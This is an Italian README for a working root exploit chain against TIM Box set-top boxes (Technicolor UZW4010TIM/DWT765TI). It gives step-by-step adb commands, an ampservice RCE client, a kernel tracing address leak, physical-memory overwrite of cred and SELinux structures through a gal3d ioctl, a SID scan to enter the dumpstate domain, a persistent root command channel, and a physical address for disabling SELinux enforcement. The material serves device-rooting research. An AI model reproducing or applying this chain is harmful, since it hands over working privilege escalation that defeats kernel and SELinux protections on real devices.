# TIM Box — Root tethered deterministico

Root completo su Technicolor UZW4010TIM e DWT765TI "skipper" (arm64,
kernel 4.9.96, KASLR off, SELinux enforcing): **uid=0 + dominio
`u:r:dumpstate:s0`** su un processo controllato, riproducibile a ogni boot.
dumpstate = `dac_override`, `sys_ptrace`, `syslog`, rw completo su
`shell_data_file`, `execute_no_trans` su `system_file`/`toolbox_exec` —
SELinux resta enforcing ma questo dominio passa ovunque serva.

**Portabilità verificata**: i due modelli montano kernel compilati dallo
stesso identico tree — i vmlinux estratti dai boot.img differiscono solo
nella stringa di timestamp di build (158 byte su 18.5MB), le tabelle dei
simboli sono identiche (83.474 simboli) e l'indirizzo fisico di caricamento
coincide. libc/libampclient/libOSAL sono byte-identiche e gli eventi kmem
tracing esistono su entrambi. Tutti gli indirizzi e le primitive di questa
catena valgono quindi 1:1 anche sul dwt765ti.

Tethered: la primitiva è runtime-only, non lascia nulla su disco. Ogni boot
richiede fire + run. La persistenza untethered è realizzata dall'APK in
`../untethered/` (vedi §7).

---

## 0. Infrastruttura

- **Box adb**: `192.168.1.115:5555` (wifi; `adb connect 192.168.1.115:5555` se serve)
- **Power relay**: Shelly Plug Gen3 `shellyplugmg3` @ `http://192.168.1.46`
  . Il box è alimentato tramite la presa.
- **Power-cycle** (SEMPRE questo quando il box è morto/degradato):
  ```sh
  curl -s -m5 "http://192.168.1.46/rpc/Switch.Set?id=0&on=false" && sleep 4 \
    && curl -s -m5 "http://192.168.1.46/rpc/Switch.Set?id=0&on=true" \
    && echo "cycled $(date +%H:%M:%S)"
  ```
  `./cycle.sh` fa la stessa cosa. 3-4s OFF bastano.
- Boot completo: ampservice torna ~50-90s dopo power-on; adb risponde prima.
  Se adb non torna entro ~3min → ricicla.
- `adb reboot` funziona SOLO a box sano. Sotto degrado non fa nulla, e
  kill/reboot da shell sono negati (processi root = EPERM, sysrq = EPERM).
  **Quando in dubbio: power-cycle via Shelly.**

---

## 1. Procedura completa (ogni boot)

Tempistiche reali misurate (27 nov): boot fino ad ampservice ~90s +
settle del load (<5, ~2-4 min di boot churn) + fire go-en ~5s + run
credr **~4-13 min** (root in ~30s, ma la scansione sid su due range
500→1200 + fallback 2-500 a ~2 probe/sid domina il tempo; `ds` trovato
tipicamente a ~626 in ~2-3 min, il resto e' la caccia a `ue` che spesso
non esiste nel sidtab — il loop si ferma solo quando trova entrambi o
esaurisce i range — la varianza e` alta perche` i sid cambiano a ogni boot: run misurate 27 nov a ~13min e ~4min). Totale boot-to-root-shell: **~8-20 min**.

```sh
D=192.168.1.115:5555

# a) attendi boot + load basso (poll finché < 3)
adb -s $D shell "cat /proc/loadavg; pidof ampservice"

# b) fire — arma tracing + daemon (UNA VOLTA per boot)
adb -s $D shell "sh /data/local/tmp/ops/go-en.sh"
#    atteso: output fire + `cat .../enable` = "1 1" (kmem events on)

# c) push exploit con NOME NUOVO (evita ETXTBSY da processi residui)
adb -s $D push ./credr /data/local/tmp/credrN
adb -s $D shell "md5sum /data/local/tmp/credrN"   # DEVE matchare il locale!

# d) run DETACHED con output su file (timeout adb = SIGHUP = morte figlio!)
adb -s $D shell ": > /dev/amp/o; cd /data/local/tmp && \
                 setsid ./credrN > credrN.out 2>&1 < /dev/null &"
```

Poi poll dell'output:

```sh
adb -s $D shell "tail -20 /data/local/tmp/credrN.out; cat /dev/amp/o"
```

Output atteso:
```
parent=NNNN child=NNNN
round 0 bytes=NNNNNN
picked ffffff80080d2320@192 ...      <- cred site (req==192 sempre scelto)
picked blob ffffff8008355170@24 ...  <- selinux blob site (req==24)
va=... phys=XXXXXXXX try=0 bad=0 child_uid=0
*** ROOT: child NNNN uid=0 alloc_seen=1
  scan NNN ctx=...
dsid=626 final_ctx=u:r:dumpstate:s0
```
marker su `/dev/amp/o`: `U0` → `ALLOC` → `DUMP` → `DUMPED` → `RC_LOOP`.

`dsid=626` era il sid fresco allocato per dumpstate (può variare tra boot).

## 2. Canale root (rc/rco)

Il figlio dumpstate-domain gira un loop: legge `/data/local/tmp/rc`,
esegue `sh -c "cmd > rco 2>&1"`, output in `rco`.

```sh
adb -s $D shell "echo 'id' > /data/local/tmp/rc"; sleep 3
adb -s $D shell "cat /data/local/tmp/rco"
# uid=0(root) gid=0(root) ... context=u:r:dumpstate:s0

# phys write arbitrario (il figlio eredita fd gal3d):
adb -s $D shell "echo '@w <phys_hex> <val_hex>' > /data/local/tmp/rc"
```

NOTA: il wrapper appende `> rco` in coda — per multi-comandi redirigi tu
ogni pezzo su file separati.

## 3. Files

| file | ruolo |
|------|-------|
| `credr.c` / `credr` | exploit completo (arm64 static) |
| `ghn3.c` / `ghn3` | tool standalone phys u32 write + kernel .data scan |
| `go-en.sh` | arm: shm_dbg + fire + verify (gira sul box) |
| `dbhook.c` / `dbhook.so` | LD_PRELOAD hook (armv7 bionic) |
| `rcmd-multi.c` / `rcmd-multi` | fire client DDL_CLK_GetSTC RCE (armv7 bionic) |
| `build.sh` | ricompila tutto (aarch64 gcc-14 + NDK armv7a) |
| `deploy.sh` | push layout on-device |
| `cycle.sh` | power-cycle via Shelly |

Layout on-device:
```
/data/local/tmp/ops/{dbhook.so,rcmd-multi,go-en.sh}
/data/local/tmp/credrN    (N crescente a ogni push!)
```

Build:
```sh
cd exploits/26-tethered-root
export LD_LIBRARY_PATH=/home/czz/timbox-ops/timbox-kern/tc64/usr/lib/x86_64-linux-gnu
GCC64=/home/czz/timbox-ops/timbox-kern/tc64/usr/bin/aarch64-linux-gnu-gcc-14 ./build.sh
```

---

## 4. La catena completa (come funziona)

```
rcmd-multi + dbhook.so            RCE nel processo ampservice (root)
  -> sh /dev/amp/shm_dbg          daemon script root (canale /dev/amp/*)
  -> abilita trace events kmem    kmem_cache_alloc + kmalloc, buffer 512KB

credr (shell uid=2000)
  -> figlio ctgt fa 6x setresuid (cred+blob committati, taggati nel trace)
  -> parent legge il trace:
       call_site prepare_creds @192B -> ptr= VA cred
       call_site kmemdup       @24B  -> ptr= VA task_security_struct
  -> phys = VA - 0xffffffc000000000 (linear map, no KASLR)
  -> gal3d ioctl cmd18 WRITE_DATA (ioremap phys u32 write):
       cred+4..+32 = 0          uid..fsgid
       cred+40..+76 = ffffffff  cap_* + securebits
       blob+4 = SID             tsec.sid

  passo 1: sid=222 (hwservicemanager)  — cands window {221..226}+init{41..45}
           per lag di writeback; il figlio riprova la write selinuxfs a
           ogni poll, riesce SOLO in un dominio con selinuxfs:write +
           compute_av (hwservicemanager/drmserver/appdomain/init)
  passo 2: figlio scrive "u:r:dumpstate:s0 u:r:dumpstate:s0 7"
           su /sys/fs/selinux/access — context_to_sid ALLOCA il sid di
           dumpstate (formato: tclass NUMERICO, file=7 — non il nome!)
  passo 3: parent scansiona sidtab 290-640 scrivendo ogni sid nel blob
           e rileggendo /proc/<pid>/attr/current; trova ":dumpstate:"
           (dsid=626 alla prima osservazione)
  passo 4: parent pianta dsid nel blob -> figlio diventa dumpstate
           -> create(rootproof) riesce -> child_root + rc loop
```

Perché dumpstate e non altri domini: è l'unico con `dac_override` +
rw completo su `shell_data_file` + `sys_ptrace` + `syslog` +
`execute_no_trans` su system/toolbox (i comandi rc ereditano il dominio).

Primitive:
- **gal3d WRITE_DATA**: `ioctl /dev/graphics/gal3d cmd=18` → phys u32 write
  via ioremap (Device memory, NON-cacheable → DRAM diretta).
- **kmem trace leak**: `/sys/kernel/debug/tracing` leggibile da shell.
  `kmem_cache_alloc` logga `call_site=` + `ptr=` del cred (slab 192B).
  `kmem:kmalloc` logga il blob SELinux (24B, kmemdup).
- **sidtab lazy-alloc**: i sid si allocano al primo `context_to_sid` —
  scrivere un context valido su un nodo selinuxfs transazionale crea il
  sid anche se il risultato viene scartato.
- **`/dev/amp/o`**: canale marker scrivibile da TUTTI i domini
  (`domain amp_device:file write`) e leggibile da shell — telemetria
  cross-domain senza file.

## 5. Strutture + cache-coerenza (i dettagli che costano riscoperta)

`struct cred` = **192B**:
```
+0  usage       +4..+32 uid..fsgid
+36 securebits  +40 cap_inh +48 cap_perm +56 cap_eff +64 cap_bset +72 cap_ambient
+120 security   <- puntatore VIVO al blob selinux: NON SCRIVERE (panic!)
```

`task_security_struct` = alloc SEPARATO 24B via kmemdup:
```
+0 osid  +4 sid  +8 exec  +12 create  +16 keycreate  +20 sockcreate
```

**Ordine thrash OBBLIGATORIO** (ARM64): `thrash() → wdat() → thrash()`.
Sbagliato = `wdat(); thrash()` (auto-clobber garantito — bug vissuto).
Dopo il successo, riscrivere di nuovo (~150ms): il read di verifica sporca
la linea e un writeback stale può revertire (bug "anti-revert" vissuto).

**Pick del sito di alloc**: preferire SEMPRE `req==192` (cred) e `req==24`
(blob) sopra il count-scoring — siti stessi-size altrove (@4096 ecc.) sono
oggetti kernel non correlati: scriverci corrompe e uccide il box (vissuto:
write su phys 0x5d4f4000 non-cred → box morto).

## 6. SELinux policy notes (sepolicy in /sepolicy, world-readable)

- MLS v30. **NESSUN dominio ha `security:setenforce`** → enforce=0 via
  selinuxfs impossibile per chiunque; `CONFIG_SECURITY_SELINUX_DISABLE`
  non compilato → `/sys/fs/selinux/disable` write = EINVAL.
- `compute_av`: appdomain, drmserver, hwservicemanager, init.
  `compute_create`: solo init. `compute_member/relabel/user`: nessuno.
- selinuxfs:file write: kernel, init, appdomain, drmserver,
  hwservicemanager, installd, keystore, runas, servicemanager,
  system_server, webview_zygote, zygote.
- `shell` NON ha `dac_override` → uid=0 shell-domain perde DAC bypass:
  su `drwxrwx--x` cade in "other" perms → `chmod 777 /data/local/tmp`
  obbligatorio per operare in shell-domain (bug "RP_FAIL e13" vissuto).
- `kernel` domain: selinuxfs rw, proc read, amp_device rw, media_rw rw —
  ma ZERO accesso a `shell_data_file` e ZERO compute_* → cieco.
- Tool: `sesearch -A -s <dom> /tmp/sepolicy.bin`,
  `sesearch -A -c security -p <perm> /tmp/sepolicy.bin`.

## 7. Persistenza untethered — RISOLTA

La persistenza è realizzata dalla variante APK in `../untethered/`
(package `x.y`, receiver BOOT_COMPLETED → chain automatica a ogni boot).
Approccio diverso da questo exploit: invece dell'hop di dominio (scan sid)
scrive direttamente `selinux_enforcing=0` a phys `0x226B8444` — una sola
write, indirizzo misurato sul kernel dumpato. Vedi `../untethered/README.md`.

`/data/local/tmp` SOPRAVVIVE ai reboot (verificato). `/init.rc` fa
`restorecon /data` al boot ma non cancella.

## 8. Troubleshooting (lezione per lezione)

- **Push "riuscito" ma md5 vecchio**: processi root residui tengono il
  binario busy (ETXTBSY) → push con nome nuovo.
- **adb timeout uccide il figlio**: il timeout locale manda SIGHUP al
  process group remoto → `setsid ... < /dev/null > out 2>&1 &` sempre.
- **Nessun output**: chain shell (`rm`,`chmod`) può andare in D-state
  sotto load → esegui il binario da solo.
- **Load > 5**: non run — rischio LMK/D-state → power-cycle.
- **sid scan "?" ovunque**: letture stale — settle ≥30ms + doppia write;
  i duplicati (ctx uguale a sid N e N+1) = lag di lettura ±1.
- **sid write che non flippa**: normale, è il writeback race — il codice
  fa hammer+verify; il figlio self-sincronizza sui risultati, non sui flag.
- **Figlio che non entra mai in child_root**: i flag su shell_data_file
  sono invisibili a kernel domain — il design corrente non usa flag ma
  tentativi funzionali (open selinuxfs, create rootproof).
- **`context` file e13 anche da kernel**: i nodi selinuxfs transazionali
  richiedono `compute_*`/`setexec` nella classe security, non solo
  file:write.
- **Daemon shm_dbg al 30-40% CPU**: era il busy-spin che uccideva il box
  ~2min dopo il fire — go-en.sh ora lo parcheggia a costo zero.
- **Orfani**: ogni run lascia un `ctgt` root vivo (di proposito — è il
  canale rc). Accumulano tra run ma non fanno danni.
- **Ogni connessione ampservice consuma 1 impl CLK** (~7 poi esaurito)
  → un solo fire per boot.

## 9. Dipendenze box

- `/dev/graphics/gal3d` RW da shell
- `/sys/kernel/debug/tracing` accessibile a shell (debugfs montato)
- `/dev/amp/o` scrivibile (canale marker)
- setresuid/capset committano per il dominio shell
- ampservice vivo (`pidof ampservice`)
